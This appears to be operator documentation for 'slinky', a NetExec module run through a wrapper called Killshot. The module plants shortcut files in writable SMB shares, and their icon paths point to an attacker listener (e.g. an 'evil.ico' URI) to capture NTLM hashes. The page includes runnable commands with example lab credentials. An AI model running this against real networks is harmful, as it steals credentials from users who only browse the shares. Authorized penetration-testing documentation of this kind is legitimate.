# slinky

> **Status — Classified compatibility module:** Route: native-protocol. No independent live result retained.

## Synopsis

Creates windows shortcuts with the icon attribute containing a URI to the specified  server (default SMB) in all shares with write permissions

## What it does

`slinky` is an installed NetExec compatibility module described by its official source as: Creates windows shortcuts with the icon attribute containing a URI to the specified  server (default SMB) in all shares with write permissions. Its declared protocol surface is smb, and Killshot classifies its implementation route as `native-protocol`.

## Why and when to use it

Use `slinky` when that source-defined capability is the authorized objective and a stock module is preferable to recreating its protocol behavior. The `native-protocol` classification tells the operator whether Killshot can supply the connection objects and hooks the module actually uses.

## Prerequisites and permissions

Supply working smb authentication, satisfy the product/role/OS conditions stated by the module, and configure its source-declared options (beginning with: SERVER        IP of the listening server (running Responder, etc)). The installed metadata reports `requires_admin=not declared`; an undeclared value is not a promise that low privilege is sufficient.

## Successful output and artifacts

Successful `slinky` output is the module-specific result implied by “Creates windows shortcuts with the icon attribute containing a URI to the specified  server (default SMB) in all shares with write permissions”, emitted through its declared hooks (`none`) and native operations (`shares`). Killshot does not turn a zero exit code into fabricated evidence; retained output must contain that meaningful result.

## Usage

```text
killshot smb TARGET -u USER [-p '[REDACTED]'|-H NTLM_HASH|-k] -M slinky [-o NAME=VALUE ...]
```

## Supported Protocols

smb

## Actions

`execute`

| Property | Value |
|---|---|
| Killshot route | `native-protocol` |
| Supported protocols from installed source | `smb` |
| Generic execution hooks | `none` |
| Native connection operations | `shares` |
| Requires admin | `not declared` |
| Upstream opsec-safe declaration | `not declared` |
| Installed source | `/usr/lib/python3/dist-packages/nxc/modules/slinky.py` |

## Module Options

```text
SERVER        IP of the listening server (running Responder, etc)
NAME          LNK file name written to the share(s)
ICO_URI       Override full ICO path (e.g. http://192.168.1.2/evil.ico or \\\\192.168.1.2\\testing_path\\icon.ico)
SHARES        Specific shares to write to (comma separated, e.g. SHARES=share1,share2,share3)
IGNORE        Specific shares to ignore (comma separated, default: C$,ADMIN$,NETLOGON,SYSVOL)
CLEANUP       Cleanup (choices: True or False)
```

## Enumerate before running

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M smb-shares execute
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M smb-dir execute --set share=SYSVOL --set folder=.
```

Module check: correlate `slinky` prerequisites with its documented target, privilege, service, and artifact requirements.

**Positive evidence:** authorized write access, callback routing, listener reachability, and cleanup ownership are validated. Positive output must identify the intended target and authorized identity, not merely show that port 445 responds.

**Stop conditions:** Do not run `slinky` when its documented prerequisite evidence is absent. Also do not run when write access or callback routing is unproven, the listener is not controlled, or cleanup cannot be guaranteed.

## Examples

## Runnable compatibility command

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M slinky -o NAME=LABPC01$ -o SERVER=dc01.example.test
```

## Evidence

- No module-named retained evidence file was found.

## Routing rule

Native LDAP, SMB, MSSQL, WMI, registry, share, coercion, and connection-object operations remain on the native protocol path. Provider-compatible hooks may use Killshot's execution boundary. A mixed module retains both behaviors.

## Prerequisites and cleanup

Read the module's installed option help before execution. Product-, role-, hardware-, OS-, or vulnerability-specific prerequisites remain mandatory. Mutating modules require a reversible authorized-lab plan; a zero exit code without the module's meaningful result is not a pass.
